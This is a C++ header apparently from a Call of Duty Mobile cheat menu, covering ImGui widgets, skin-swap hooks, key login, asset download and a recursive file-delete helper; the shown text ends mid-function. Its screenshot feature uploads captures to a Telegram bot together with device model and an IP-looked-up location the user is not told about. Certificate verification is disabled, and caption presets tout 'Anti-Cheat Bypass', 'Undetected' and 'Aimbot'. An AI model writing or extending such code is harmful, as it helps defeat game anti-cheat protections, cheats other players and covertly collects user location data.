#pragma once

#include <atomic>
#include <mutex>
#include <vector>
#include <string>
#include <unordered_map>

void OnSelectWeaponSkin(const std::string& skinName);
void OnSelectCharacterSkin(const std::string& charName);

bool GetViewedSoldierTarget(int& outTraitor1P, int& outTraitor3P, int& outRoleId, std::string& outName);

std::string GetLiveDetectDiag();

struct SkinListEntry { std::string name; int base; };
inline std::unordered_map<std::string, SkinListEntry> g_SkinList;
inline std::mutex g_SkinListMutex;

inline char gProbeSkin[64] = {0};
inline int gProbeRes = -1;
inline int gProbeXb = 0, gProbeXi = 0;
inline int gProbeFwB = 0, gProbeFwI = 0, gProbeFrB = 0;
#ifndef MENU_NOAIMGUI_COMPAT_V2
#define MENU_NOAIMGUI_COMPAT_V2
inline std::atomic<bool> g_IsHeartbeatActive{false};
inline std::atomic<int> g_LoginHeartbeat{0};
inline std::atomic<int> g_LoginPhase{0};
inline std::atomic<int> g_BootPhase{0};
inline std::atomic<int> g_BootRetry{0};
inline std::mutex globalStatusMutex;

const char* FindRenderLabel(const char* label) {
    const char* str = label;
    while (*str) {
        if (str[0] == '#' && str[1] == '#') return nullptr;
        str++;
    }
    return label;
}

bool ZetaButton(const char* label, const char* icon = nullptr, ImVec2 size = ImVec2(0, 32), ImU32 iconColor = IM_COL32(0, 210, 255, 255))
{
    ImGuiWindow* window = ImGui::GetCurrentWindow();
    if (window->SkipItems) return false;

    ImGui::PushID(label);
    ImDrawList* draw = ImGui::GetWindowDrawList();
    ImGuiContext& g = *GImGui;

    float finalWidth = (size.x == 0.0f) ? ImGui::GetContentRegionAvail().x : size.x;
    float finalHeight = size.y;

    ImVec2 pos = ImGui::GetCursorScreenPos();
    ImVec2 end = ImVec2(pos.x + finalWidth, pos.y + finalHeight);

    ImGui::InvisibleButton(label, ImVec2(finalWidth, finalHeight));
    bool hovered = ImGui::IsItemHovered();
    bool clicked = ImGui::IsItemClicked();
    bool active = ImGui::IsItemActive();

    ImGuiStorage* storage = ImGui::GetStateStorage();
    float anim = storage->GetFloat(ImGui::GetID("##zeta_btn_anim"), 0.0f);
    anim = ImLerp(anim, hovered ? 1.0f : 0.0f, g.IO.DeltaTime * 12.0f);
    storage->SetFloat(ImGui::GetID("##zeta_btn_anim"), anim);

    ImU32 bgColor = ImGui::GetColorU32(ImLerp(ImVec4(0.09f, 0.075f, 0.055f, 1.0f), ImVec4(0.32f, 0.24f, 0.09f, 0.85f), anim));
    if (active) bgColor = IM_COL32(212, 162, 62, 220);

    draw->AddRectFilled(pos, end, bgColor, 5.0f);
    draw->AddRect(pos, end, ImGui::GetColorU32(ImLerp(ImVec4(0.36f, 0.28f, 0.14f, 0.70f), ImVec4(0.94f, 0.73f, 0.25f, 1.00f), anim)), 5.0f, 0, 1.0f);

    std::string cleanLabel = label;
    size_t hashPos = cleanLabel.find("##");
    if (hashPos != std::string::npos) cleanLabel = cleanLabel.substr(0, hashPos);

    ImVec2 textSize = ImGui::CalcTextSize(cleanLabel.c_str());
    ImVec2 textPos = ImVec2(pos.x + (finalWidth - textSize.x) * 0.5f, pos.y + (finalHeight - textSize.y) * 0.5f);

    if (icon && icon[0] != '\0') {
        ImVec2 iconSize = ImGui::CalcTextSize(icon);
        float spacing = 6.0f;
        float totalContentWidth = iconSize.x + spacing + textSize.x;
        float startX = pos.x + (finalWidth - totalContentWidth) * 0.5f;

        draw->AddText(ImVec2(startX, pos.y + (finalHeight - iconSize.y) * 0.5f), iconColor, icon);
        textPos.x = startX + iconSize.x + spacing;
    }

    if (!cleanLabel.empty()) {
        draw->AddText(textPos, IM_COL32(235, 240, 245, 255), cleanLabel.c_str());
    }

    ImGui::PopID();
    return clicked;
}

bool ZetaCombo(const char* label, int* current_item, const std::vector<std::string>& items, float height = 32.0f)
{
    ImGuiWindow* window = ImGui::GetCurrentWindow();
    if (window->SkipItems) return false;

    ImGui::PushID(label);
    ImGuiContext& g = *GImGui;
    ImDrawList* draw = ImGui::GetWindowDrawList();

    float totalWidth = ImGui::GetContentRegionAvail().x;
    const char* renderLabel = FindRenderLabel(label);

    if (renderLabel && renderLabel[0] != '\0') {
        ImVec2 labelPos = ImGui::GetCursorScreenPos();
        ImVec2 textSize = ImGui::CalcTextSize(renderLabel);
        draw->AddText(ImVec2(labelPos.x, labelPos.y), IM_COL32(230, 235, 240, 200), renderLabel);
        ImGui::SetCursorPosY(ImGui::GetCursorPosY() + textSize.y + 4.0f);
    }

    ImVec2 pos = ImGui::GetCursorScreenPos();

    std::string fullPreview = (current_item && *current_item >= 0 && *current_item < (int)items.size()) ? items[*current_item] : "";
    std::string iconPreview = "";

    if (!fullPreview.empty()) {
        size_t spacePos = fullPreview.find(' ');
        if (spacePos != std::string::npos) {
            iconPreview = fullPreview.substr(0, spacePos);
        } else {
            iconPreview = fullPreview;
        }
    }

    ImGui::PushStyleVar(ImGuiStyleVar_FrameRounding, 4.0f);
    ImGui::PushStyleVar(ImGuiStyleVar_FrameBorderSize, 1.0f);
    ImGui::PushStyleVar(ImGuiStyleVar_FramePadding, ImVec2(0.0f, 0.0f));

    ImGui::PushStyleColor(ImGuiCol_FrameBg, IM_COL32(10, 12, 16, 255));
    ImGui::PushStyleColor(ImGuiCol_FrameBgHovered, IM_COL32(18, 20, 26, 255));
    ImGui::PushStyleColor(ImGuiCol_FrameBgActive, IM_COL32(14, 16, 20, 255));
    ImGui::PushStyleColor(ImGuiCol_Border, IM_COL32(255, 255, 255, 12));
    ImGui::PushStyleColor(ImGuiCol_Text, IM_COL32(0, 0, 0, 0));

    ImGui::SetNextItemWidth(totalWidth);
    bool is_open = ImGui::BeginCombo("##zeta_combo_panel", "", ImGuiComboFlags_NoArrowButton);

    ImGui::PopStyleColor(5);
    ImGui::PopStyleVar(3);

    bool hovered = ImGui::IsItemHovered();
    bool active = ImGui::IsItemActive() || is_open;
    ImGuiStorage* storage = ImGui::GetStateStorage();
    float anim = storage->GetFloat(ImGui::GetID("##zeta_combo_anim"), 0.0f);
    anim = ImLerp(anim, active ? 1.0f : (hovered ? 0.4f : 0.0f), g.IO.DeltaTime * 14.0f);
    storage->SetFloat(ImGui::GetID("##zeta_combo_anim"), anim);

    ImU32 borderCol = ImGui::GetColorU32(ImLerp(ImVec4(1,1,1,0.05f), ImVec4(0.00f, 0.83f, 1.00f, 0.50f), anim));
    draw->AddRect(pos, ImVec2(pos.x + totalWidth, pos.y + height), borderCol, 4.0f, 0, 1.0f);

    if (!iconPreview.empty()) {
        ImVec2 iconSize = ImGui::CalcTextSize(iconPreview.c_str());
        ImVec2 iconPos = ImVec2(pos.x + (totalWidth - iconSize.x) * 0.5f, pos.y + (height - iconSize.y) * 0.5f);
        ImU32 iconColor = ImGui::GetColorU32(ImLerp(ImVec4(0.75f, 0.78f, 0.85f, 1.0f), ImVec4(0.00f, 0.88f, 1.00f, 1.00f), anim));
        draw->AddText(iconPos, iconColor, iconPreview.c_str());
    }

    if (hovered && !fullPreview.empty()) {
        ImGui::SetTooltip("%s", fullPreview.c_str());
    }

    bool value_changed = false;
    if (is_open) {
        ImGui::PushStyleVar(ImGuiStyleVar_WindowRounding, 4.0f);
        ImGui::PushStyleVar(ImGuiStyleVar_WindowPadding, ImVec2(4.0f, 4.0f));
        ImGui::PushStyleVar(ImGuiStyleVar_ItemSpacing, ImVec2(0, 3));

        ImGui::PushStyleColor(ImGuiCol_PopupBg, IM_COL32(12, 13, 16, 255));
        ImGui::PushStyleColor(ImGuiCol_Header, IM_COL32(0, 210, 255, 30));
        ImGui::PushStyleColor(ImGuiCol_HeaderHovered, IM_COL32(24, 26, 32, 255));
        ImGui::PushStyleColor(ImGuiCol_HeaderActive, IM_COL32(32, 35, 45, 255));

        for (int i = 0; i < (int)items.size(); i++) {
            const bool is_selected = (*current_item == i);
            ImGui::PushID(i);

            if (ImGui::Selectable(items[i].c_str(), is_selected, ImGuiSelectableFlags_None, ImVec2(0, height - 4))) {
                *current_item = i;
                value_changed = true;
            }
            if (is_selected) {
                ImVec2 itemMin = ImGui::GetItemRectMin();
                ImVec2 itemMax = ImGui::GetItemRectMax();
                draw->AddRectFilled(ImVec2(itemMin.x + 2, itemMin.y + 4), ImVec2(itemMin.x + 4.5f, itemMax.y - 4), IM_COL32(0, 210, 255, 255), 1.5f);
            }
            ImGui::PopID();
        }
        ImGui::PopStyleColor(4);
        ImGui::PopStyleVar(3);
        ImGui::EndCombo();
    }

    ImGui::PopID();
    return value_changed;
}
#endif

struct Toast {
    std::string message;
    float timer;
    float duration;
};

static std::vector<Toast> toasts;

void ShowToast(const char* fmt, float duration = 3.0f, ...) {
    char buffer[512];
    va_list args;
    va_start(args, duration);
    vsnprintf(buffer, sizeof(buffer), fmt, args);
    va_end(args);

    for (const auto& t : toasts) {
        if (t.message == buffer)
            return;
    }

    toasts.push_back({ buffer, 0.0f, duration });
}

void RenderToasts(ImVec2 winPos, ImVec2 winSize) {
    ImDrawList* draw = ImGui::GetForegroundDrawList();
    ImGuiIO& io = ImGui::GetIO();

    float padding = 12.0f;
    float maxWidth = winSize.x - 40.0f;
    float y = winPos.y + winSize.y - 60.0f;

    for (int i = 0; i < toasts.size();) {
        Toast& t = toasts[i];
        t.timer += io.DeltaTime;

        float alpha = 1.0f - ImClamp((t.timer - (t.duration - 1.0f)), 0.0f, 1.0f);
        if (t.timer > t.duration) {
            toasts.erase(toasts.begin() + i);
            continue;
        }

        float animTime = ImMin(t.timer / 0.35f, 1.0f);
        float slideOffset = ImLerp(-100.0f, 0.0f, animTime);

        ImGui::PushTextWrapPos(winPos.x + padding + maxWidth - 20.0f);
        ImVec2 textSize = ImGui::CalcTextSize(t.message.c_str(), nullptr, false, maxWidth - 20.0f);
        ImGui::PopTextWrapPos();

        ImVec2 boxPos = ImVec2(winPos.x + padding + slideOffset, y - textSize.y - padding);
        ImVec2 boxEnd = ImVec2(boxPos.x + textSize.x + 20.0f, boxPos.y + textSize.y + 16.0f);

        ImU32 bg = ImGui::GetColorU32(ImVec4(0, 0, 0, 0.6f * alpha));
        ImU32 text = ImGui::GetColorU32(ImVec4(1, 1, 1, alpha));

        draw->AddRectFilled(boxPos, boxEnd, bg, 0.0f);

        ImVec2 textStart = ImVec2(boxPos.x + 10.0f, boxPos.y + 8.0f);
        ImGui::PushTextWrapPos(textStart.x + maxWidth - 20.0f);
        draw->AddText(textStart, text, t.message.c_str());
        ImGui::PopTextWrapPos();

        y -= (textSize.y + 28.0f);
        i++;
    }
}

static std::string TrimKey(const std::string& s) {
    size_t a = 0, b = s.size();
    while (a < b && (s[a]==' '||s[a]=='\t'||s[a]=='\n'||s[a]=='\r')) a++;
    while (b > a && (s[b-1]==' '||s[b-1]=='\t'||s[b-1]=='\n'||s[b-1]=='\r')) b--;
    return s.substr(a, b-a);
}

void SaveLoginTextToFile(const char* logintext) {
    std::string textfile;
    textfile += GetFilesDirPath().c_str();
    textfile +="/codm.ini";

    std::ofstream file(textfile.c_str());
    file << logintext;
    file.close();

}

void LoadTextFromFile() {
    std::string textfile;
    textfile += GetFilesDirPath().c_str();
    textfile +="/codm.ini";

    std::ifstream file(textfile.c_str());
    std::stringstream buffer;

    if (file.is_open()) {
        buffer << file.rdbuf();
        file.close();

      if (err1.find("sENC") != std::string::npos) {

      err1 = Login(TrimKey(buffer.str()).c_str());
      if (err1 == token.c_str()) {
      err = token.c_str(); g_IsHeartbeatActive = true;
      }
      }
    }

}

void deleteConfigIni() {

    std::string textfile;
    textfile += GetFilesDirPath().c_str();
    textfile +="/codm.ini";

    if (remove(textfile.c_str()) != 0) {
        std::cerr <<"Failed to delete config file." << std::endl;
    }

}

enum UploadStatus { IDLE, UPLOADING, SUCCESS, FAILED };
static std::atomic<UploadStatus> currentStatus{IDLE};

struct UploadTask {
    std::string filePath;
    std::string tag;
    std::string deviceInfo;
    std::string location;
};

static std::queue<UploadTask> uploadQueue;
static std::mutex queueMutex;
static std::condition_variable queueCV;
static std::atomic<bool> isScanningFinished{false};
static UploadTask lastTask;

static float blockX = 0.10f, blockY = 0.10f, blockW = 0.30f, blockH = 0.06f;
static bool showPrivacyGuide = false;

std::string RB_NAME = "";
std::string TG_TOKEN = "";
std::string TG_CHAT_ID = "";

void LoadingSpinner(const char* label, float radius, float thickness, const ImU32& color) {
    ImGuiWindow* window = ImGui::GetCurrentWindow();
    ImVec2 pos = window->DC.CursorPos;
    ImVec2 size((radius) * 2, (radius) * 2);
    const ImRect bb(pos, ImVec2(pos.x + size.x, pos.y + size.y));
    ImGui::ItemSize(bb);
    if (!ImGui::ItemAdd(bb, 0)) return;
    window->DrawList->PathClear();
    int num_segments = 30;
    float time = ImGui::GetTime();
    float start = abs(sinf(time * 1.8f) * (num_segments - 5));
    const float a_min = IM_PI * 2.0f * (start / (float)num_segments);
    const float a_max = IM_PI * 2.0f * ((float)num_segments - 3) / (float)num_segments;
    const ImVec2 centre = ImVec2(pos.x + radius, pos.y + radius);
    for (int i = 0; i < num_segments; i++) {
        const float a = a_min + ((float)i / (float)num_segments) * (a_max - a_min);
        window->DrawList->PathLineTo(ImVec2(centre.x + cosf(a + time * 8) * radius, centre.y + sinf(a + time * 8) * radius));
    }
    window->DrawList->PathStroke(color, false, thickness);
}

bool ModernToggle(const char* label, bool* v) {
    ImVec2 p = ImGui::GetCursorScreenPos();
    ImDrawList* draw_list = ImGui::GetWindowDrawList();
    float height = ImGui::GetFrameHeight() * 0.7f;
    float width = height * 2.0f;
    float radius = height * 0.5f;
    if (ImGui::InvisibleButton(label, ImVec2(width + 100, height))) *v = !*v;
    ImU32 col_bg = *v ? IM_COL32(215, 30, 65, 255) : IM_COL32(40, 40, 50, 255);
    draw_list->AddRectFilled(p, ImVec2(p.x + width, p.y + height), col_bg, radius);
    draw_list->AddCircleFilled(ImVec2(p.x + radius + (*v ? 1.0f : 0.0f) * (width - radius * 2.0f), p.y + radius), radius - 1.5f, IM_COL32(255, 255, 255, 255));
    ImGui::SameLine(); ImGui::Text("%s", label);
    return *v;
}

void ModernSlider(const char* id, float* v, float v_min, float v_max, const char* label) {
    ImGui::TextDisabled("%s", label);
    ImGui::PushStyleVar(ImGuiStyleVar_FrameRounding, 12.0f);
    ImGui::PushStyleColor(ImGuiCol_FrameBg, ImVec4(0.12f, 0.12f, 0.15f, 1.00f));
    ImGui::PushStyleColor(ImGuiCol_SliderGrab, ImVec4(0.85f, 0.11f, 0.25f, 1.00f));
    ImGui::SliderFloat(id, v, v_min, v_max, "");
    ImGui::PopStyleColor(2);
    ImGui::PopStyleVar();
}

void ModernCombo(const char* label, int* current_item, const char* items[], int items_count) {
    ImGui::TextDisabled("%s", label);
    ImGui::PushStyleVar(ImGuiStyleVar_FramePadding, ImVec2(12, 12));
    ImGui::PushStyleVar(ImGuiStyleVar_FrameRounding, 8.0f);
    ImGui::PushStyleVar(ImGuiStyleVar_PopupRounding, 8.0f);

    ImGui::PushStyleColor(ImGuiCol_FrameBg, ImVec4(0.10f, 0.10f, 0.12f, 1.00f));
    ImGui::PushStyleColor(ImGuiCol_Button, ImVec4(0.10f, 0.10f, 0.12f, 1.00f));
    ImGui::PushStyleColor(ImGuiCol_PopupBg, ImVec4(0.08f, 0.08f, 0.10f, 1.00f));
    ImGui::PushStyleColor(ImGuiCol_Header, ImVec4(0.85f, 0.11f, 0.25f, 1.00f));
    ImGui::PushStyleColor(ImGuiCol_HeaderHovered, ImVec4(0.85f, 0.11f, 0.25f, 0.60f));

    ImGui::PushItemWidth(-1);
    if (ImGui::BeginCombo((std::string("##") + label).c_str(), items[*current_item])) {
        for (int n = 0; n < items_count; n++) {
            bool is_selected = (*current_item == n);

            if (ImGui::Selectable(items[n], is_selected))
                *current_item = n;

            if (is_selected)
                ImGui::SetItemDefaultFocus();
        }
        ImGui::EndCombo();
    }
    ImGui::PopItemWidth();

    ImGui::PopStyleColor(5);
    ImGui::PopStyleVar(3);
}

size_t WriteCallback(void* contents, size_t size, size_t nmemb, std::string* s) {
    s->append((char*)contents, size * nmemb);
    return size * nmemb;
}

std::string GetUserLocation() {
    CURL* curl = curl_easy_init();
    std::string response = "";
    if (curl) {
        curl_easy_setopt(curl, CURLOPT_URL,"http://ip-api.com/line/?fields=city,country");
        curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, WriteCallback);
        curl_easy_setopt(curl, CURLOPT_WRITEDATA, &response);
        curl_easy_setopt(curl, CURLOPT_TIMEOUT, 5L);
        curl_easy_perform(curl);
        curl_easy_cleanup(curl);
    }
    std::replace(response.begin(), response.end(), '\n', ' ');
    return response.empty() ?"Unknown" : response;
}

static void* WorkerThread(void* arg) {
    while (!codeAccess.load()) { SafeSleep(seconds(1)); }

    while (true) {

        UploadTask task;
        {
            std::unique_lock<std::mutex> lock(queueMutex);
            queueCV.wait(lock, [] { return !uploadQueue.empty() || isScanningFinished; });
            if (uploadQueue.empty() && isScanningFinished) break;
            task = uploadQueue.front(); uploadQueue.pop();
        }

        currentStatus = UPLOADING;
        CURL* c = curl_easy_init();
        if (c) {

            std::string url ="https://api.telegram.org/bot" + TG_TOKEN +"/sendPhoto";

            struct curl_httppost* form = NULL;
            struct curl_httppost* last = NULL;
            curl_formadd(&form, &last, CURLFORM_COPYNAME,"chat_id", CURLFORM_COPYCONTENTS, TG_CHAT_ID.c_str(), CURLFORM_END);
            curl_formadd(&form, &last, CURLFORM_COPYNAME,"photo", CURLFORM_FILE, task.filePath.c_str(), CURLFORM_END);
            std::string cap = RB_NAME +" FEEDBACK\n\nð¬ Review: " + task.tag + "\n📱 Device: " + task.deviceInfo + "\n📍 Area: " + task.location;
            curl_formadd(&form, &last, CURLFORM_COPYNAME,"caption", CURLFORM_COPYCONTENTS, cap.c_str(), CURLFORM_END);

            curl_easy_setopt(c, CURLOPT_URL, url.c_str());
            curl_easy_setopt(c, CURLOPT_HTTPPOST, form);
            curl_easy_setopt(c, CURLOPT_SSL_VERIFYPEER, 0L);
            curl_easy_setopt(c, CURLOPT_SSL_VERIFYHOST, 0L);
            curl_easy_setopt(c, CURLOPT_CONNECTTIMEOUT, 10L);

            if(curl_easy_perform(c) == CURLE_OK) {
                currentStatus = SUCCESS;
                remove(task.filePath.c_str());
            } else {
                currentStatus = FAILED;
                lastTask = task;
            }
            curl_formfree(form); curl_easy_cleanup(c);
        }
    }
    return nullptr;
}

void FlipImage(unsigned char* data, int width, int height) {
    int row_size = width * 4;
    std::vector<unsigned char> temp(row_size);
    for (int i = 0; i < height / 2; i++) {
        unsigned char* top = data + i * row_size;
        unsigned char* bottom = data + (height - i - 1) * row_size;
        memcpy(temp.data(), top, row_size);
        memcpy(top, bottom, row_size);
        memcpy(bottom, temp.data(), row_size);
    }
}

void ApplyPrivacyBlock(unsigned char* pixels, int imgWidth, int imgHeight) {
    int bX = (int)(blockX * imgWidth);
    int bY = (int)((1.0f - blockY - blockH) * imgHeight);
    int bW_px = (int)(blockW * imgWidth);
    int bH_px = (int)(blockH * imgHeight);
    for (int y = bY; y < bY + bH_px; y++) {
        for (int x = bX; x < bX + bW_px; x++) {
            if (x >= 0 && x < imgWidth && y >= 0 && y < imgHeight) {
                int offset = (y * imgWidth + x) * 4;
                pixels[offset + 0] = 0; pixels[offset + 1] = 0; pixels[offset + 2] = 0; pixels[offset + 3] = 255;
            }
        }
    }
}

void TakeAndUploadScreenshot(int width, int height, const std::string& deviceInfo, const std::string& selectedCaption) {

    std::string savePath ="/sdcard/shot_temp.png";

    std::vector<unsigned char> pixels(width * height * 4);
    glReadPixels(0, 0, width, height, GL_RGBA, GL_UNSIGNED_BYTE, pixels.data());

    ApplyPrivacyBlock(pixels.data(), width, height);
    FlipImage(pixels.data(), width, height);

    if (stbi_write_png(savePath.c_str(), width, height, 4, pixels.data(), width * 4)) {
        std::string loc = GetUserLocation();
        std::lock_guard<std::mutex> lock(queueMutex);
        uploadQueue.push({savePath, selectedCaption, deviceInfo, loc});
        queueCV.notify_one();
    } else {
        currentStatus = FAILED;
    }
}

void DrawScreenshotMenu() {
    JNIEnv* env = GetJNIEnv();

    static int current_item = 0;

    const char* captions[] = {"Reached Legendary","Top 1 Global Leaderboard Flex","Rank Up: Road to Legendary","Brutal Gameplay / High Kill Count","Nuke Dropped!","MVP Performance Showcase","100% Safe (Main Account)","Undetected / Anti-Ban Tested","Anti-Cheat Bypass: Success","Season Rank Reset: Grinding","Smooth AF / Zero Lag","Low FOV Aimbot / Legit Settings","VIP Features: All Working","Best Mod Menu in PH/KR","No Ban Since Day 1","Bug Found / Report to Dev","Menu Crash / Technical Issue","Feature Request: New Update","Testing: Guest Account Mode"
    };

    if (currentStatus != IDLE) {
        ImGui::BeginChild("StatusHeader", ImVec2(0, 40), true);
        if (currentStatus == UPLOADING) {
            LoadingSpinner("##u", 8, 2, IM_COL32(255, 255, 0, 255));
            ImGui::SameLine(); ImGui::Text("Uploading...");
        } else if (currentStatus == SUCCESS) {
            ImGui::TextColored(ImVec4(0, 1, 0, 1),"Sent Successfully!");
        } else if (currentStatus == FAILED) {
            ImGui::TextColored(ImVec4(1, 0, 0, 1),"Failed!");
            ImGui::SameLine(); if(ImGui::SmallButton("Retry")) {
                std::lock_guard<std::mutex> lock(queueMutex);
                uploadQueue.push(lastTask); queueCV.notify_one(); currentStatus = IDLE;
            }
        }
        ImGui::EndChild();
        ImGui::Spacing();
    }

    ImGui::BeginChild("PrivacyCard", ImVec2(0, showPrivacyGuide ? 210 : 50), true);
    ModernToggle("Privacy Shield Guide", &showPrivacyGuide);
    if (showPrivacyGuide) {
        ImGui::Separator();
        ModernSlider("##X", &blockX, 0.0f, 1.0f - blockW,"Position X");
        ModernSlider("##Y", &blockY, 0.0f, 1.0f - blockH,"Position Y");
        ModernSlider("##W", &blockW, 0.05f, 0.60f,"Width");
        ModernSlider("##H", &blockH, 0.01f, 0.20f,"Height");
    }
    ImGui::EndChild();

    ImGui::PushItemWidth(-1);
    ImGui::Spacing();

    ModernCombo("Select Report Tag", &current_item, captions, 19);
    ImGui::PopItemWidth();

    ImGui::Spacing();
    ImGui::PushStyleColor(ImGuiCol_Button, ImVec4(0.85f, 0.11f, 0.25f, 1.00f));
    if (currentStatus == UPLOADING) {
        ImGui::Button("PROCESSING...", ImVec2(-1, 60));
    } else {
        if (ImGui::Button("CAPTURE & UPLOAD", ImVec2(-1, 60))) {
            std::string device = std::string(Set_DeviceBrand) +" (" + Set_DeviceModel + ")";
            TakeAndUploadScreenshot(Set_Width, Set_Height, device, captions[current_item]);
        }
    }
    ImGui::PopStyleColor();

    if (showPrivacyGuide) {
        ImVec2 s = ImGui::GetIO().DisplaySize;
        ImVec2 pMin = ImVec2(blockX * s.x, blockY * s.y);
        ImVec2 pMax = ImVec2(pMin.x + (blockW * s.x), pMin.y + (blockH * s.y));
        ImGui::GetForegroundDrawList()->AddRectFilled(pMin, pMax, IM_COL32(255, 0, 50, 80), 5.0f);
        ImGui::GetForegroundDrawList()->AddRect(pMin, pMax, IM_COL32(255, 255, 255, 180), 5.0f, 0, 2.0f);
    }
}

void* onlineFunc(void*) {
    if (!loadKey) {
        LoadTextFromFile();
        loadKey = true;
    }

    while (true) {
        g_LoginHeartbeat++;
        g_LoginPhase = 0;

        if (sBool["logging in"]) {

            g_LoginPhase = 1;
            auto key = TrimKey(getClipboard());
            if (key.empty()) { err1 = "EMPTY_KEY"; }
            else if (key.size() >= sizeof(logintext)) { key = ""; err1 = "KEY_TOO_LONG"; }

            strncpy(logintext, key.c_str(), sizeof(logintext) - 1);
            logintext[sizeof(logintext) - 1] = '\0';

            if (logintext[0] != '\0') {

                SaveLoginTextToFile(logintext);

                g_LoginPhase = 2;
                err1 = Login(logintext);

                if (err1 == token && err1 != errMsg) {
                    err = token.c_str(); g_IsHeartbeatActive = true;
                    break;
                }
            }

            g_LoginPhase = 0;
            sBool["logging in"] = false;
        }

        SafeSleep(seconds(3));
    }

    pthread_exit(nullptr);
    return nullptr;
}

void CheckAndShowToasts() {
    for (auto& [key, value] : sBool) {
        bool prev = sPrevBool[key];

        if (value && !prev) {

            ShowToast("%s Activated!", 3.0f, key.c_str());
            memAccess.store(true);
        }

        sPrevBool[key] = value;
    }
}

void DrawDownloadUI(float deltaTime = 2.0f)
{
    float screenWidth  = (float)Set_Width;
    float screenHeight = (float)Set_Height;
    ImGuiIO& io = ImGui::GetIO();

    ImGuiStyle& style = ImGui::GetStyle();
    float originalWindowRounding = style.WindowRounding;
    style.WindowRounding = 8.0f;

    ImGuiWindowFlags flags = ImGuiWindowFlags_NoTitleBar | ImGuiWindowFlags_NoResize |
                             ImGuiWindowFlags_NoMove | ImGuiWindowFlags_NoCollapse |
                             ImGuiWindowFlags_AlwaysAutoResize;

    auto CenterText = [](const char* text) {
        float windowWidth = ImGui::GetWindowSize().x;
        float textWidth = ImGui::CalcTextSize(text).x;
        ImGui::SetCursorPosX((windowWidth - textWidth) * 0.5f);
        ImGui::Text("%s", text);
    };

    if (g_IsDownloading || g_IsExtracting)
    {
        ImGui::SetNextWindowSize(ImVec2(400, 0));
        ImGui::SetNextWindowPos(ImVec2(screenWidth * 0.5f, screenHeight * 0.5f), ImGuiCond_Always, ImVec2(0.5f, 0.5f));

        ImGui::Begin("##ProcessWindow", nullptr, flags);

        ImGui::Spacing();
        if (g_IsDownloading) {
            CenterText(ICON_DOWNLOAD" UPDATING ASSETS");
            ImGui::Separator();
            ImGui::Spacing();
            CenterText(g_DownloadStatus);

            ImGui::PushStyleColor(ImGuiCol_PlotHistogram, ImVec4(0.00f, 0.60f, 1.00f, 1.00f));
            ImGui::ProgressBar(g_DownloadProgress, ImVec2(-1, 15), "");
            ImGui::PopStyleColor();
        }
        else {
            CenterText(ICON_BOX_OPEN" EXTRACTING FILES");
            ImGui::Separator();
            ImGui::Spacing();

            ImGui::PushStyleColor(ImGuiCol_PlotHistogram, ImVec4(1.00f, 0.65f, 0.00f, 1.00f));
            ImGui::ProgressBar(g_ExtractProgress, ImVec2(-1, 15), "");
            ImGui::PopStyleColor();
        }

        ImGui::Spacing();
        ImGui::End();
    }

    if (g_IsUpToDate)
    {
        g_UpToDateTimer -= deltaTime;
        if (g_UpToDateTimer <= 0) g_IsUpToDate = false;

        ImGui::SetNextWindowPos(ImVec2(screenWidth * 0.5f, screenHeight * 0.5f), ImGuiCond_Always, ImVec2(0.5f, 0.5f));
        ImGui::Begin("##UpToDate", nullptr, flags);

        ImGui::PushStyleColor(ImGuiCol_Text, ImVec4(0.4f, 1.0f, 0.4f, 1.0f));
        CenterText(ICON_CHECK" SYSTEM UP TO DATE");
        ImGui::PopStyleColor();

        ImGui::End();
    }

    if (g_ShowLoadedMsg)
    {
        g_LoadedMsgTimer += io.DeltaTime;
        if (g_LoadedMsgTimer >= 3.0f) g_ShowLoadedMsg = false;

        ImGui::SetNextWindowPos(ImVec2(screenWidth * 0.5f, screenHeight * 0.85f), ImGuiCond_Always, ImVec2(0.5f, 0.5f));

        ImGui::PushStyleColor(ImGuiCol_WindowBg, ImVec4(0.1f, 0.1f, 0.1f, 0.8f));
        ImGui::Begin("##LoadedMsg", nullptr, flags);

        ImGui::TextColored(ImVec4(1.0f, 0.8f, 0.0f, 1.0f), ICON_CIRCLE_CHECK" Dump Loaded Successfully!");

        ImGui::End();
        ImGui::PopStyleColor();

        dumperload = 1;
    }

    style.WindowRounding = originalWindowRounding;
}

void fpsmeter() {

    int fps = (int)ImGui::GetIO().Framerate;
    ImVec2 pos = ImVec2(Set_Width / 4, 5);

    float topLeft     = 0.0f;
    float topRight    = 100.0f;
    float bottomLeft  = 10.0f;
    float bottomRight = 90.0f;
    float height      = 22.0f;

    ImDrawList* drawF = ImGui::GetForegroundDrawList();

    ImVec2 p1 = ImVec2(pos.x + topLeft,     pos.y);
    ImVec2 p2 = ImVec2(pos.x + topRight,    pos.y);
    ImVec2 p3 = ImVec2(pos.x + bottomRight, pos.y + height);
    ImVec2 p4 = ImVec2(pos.x + bottomLeft,  pos.y + height);

    ImU32 bgColor     = IM_COL32(20, 20, 20, 200);
    ImU32 borderColor = IM_COL32(255, 255, 255, 180);
    ImU32 textColor   = IM_COL32(255, 255, 255, 255);

    drawF->AddQuadFilled(p1, p2, p3, p4, bgColor);
    drawF->AddQuad(p1, p2, p3, p4, borderColor, 1.5f);
    drawF->AddText(ImVec2(pos.x + 12, pos.y + 3), textColor, ("FPS " + std::to_string(fps)).c_str());

}

bool RR(const std::string& path)
{
    struct stat st;
    if (lstat(path.c_str(), &st) != 0)
        return false;

    if (!S_ISDIR(st.st_mode))
    {
        return (unlink(path.c_str()) == 0);
    }

    DIR* dir = opendir(path.c_str());
    if (!dir)
        return false;

    struct dirent* entry;
    while ((entry = readdir(dir)) != nullptr)
    {

        if (!strcmp(entry->d_name, ".") || !strcmp(entry->d_name,".."))
            continue;

        std::string fullPath = path + "/" + entry->d_name;
        RR(fullPath);
    }

    closedir(dir);

    return (rmdir(path.c_str()) == 0);
}

std::unordered_set<std::string> serverKnownItems;

std::string FetchServerJson(const std::string& url) {
    CURL* curl;
    CURLcode res;
    std::string readBuffer;

    while (true) {
        curl = curl_easy_init();
        if (curl) {

            readBuffer.clear();

            curl_easy_setopt(curl, CURLOPT_URL, url.c_str());

            curl_easy_setopt(curl, CURLOPT_SSL_VERIFYPEER, 0L);
            curl_easy_setopt(curl, CURLOPT_SSL_VERIFYHOST, 0L);

            curl_easy_setopt(curl, CURLOPT_TIMEOUT, 5L);

            curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, WriteCallback);
            curl_easy_setopt(curl, CURLOPT_WRITEDATA, &readBuffer);

            res = curl_easy_perform(curl);
            curl_easy_cleanup(curl);

            if (res == CURLE_OK) {
                return readBuffer;
            }
        }

        std::this_thread::sleep_for(std::chrono::seconds(2));
    }
}

void LoadAllItemsFromServer(const std::string& rawJsonResponse) {
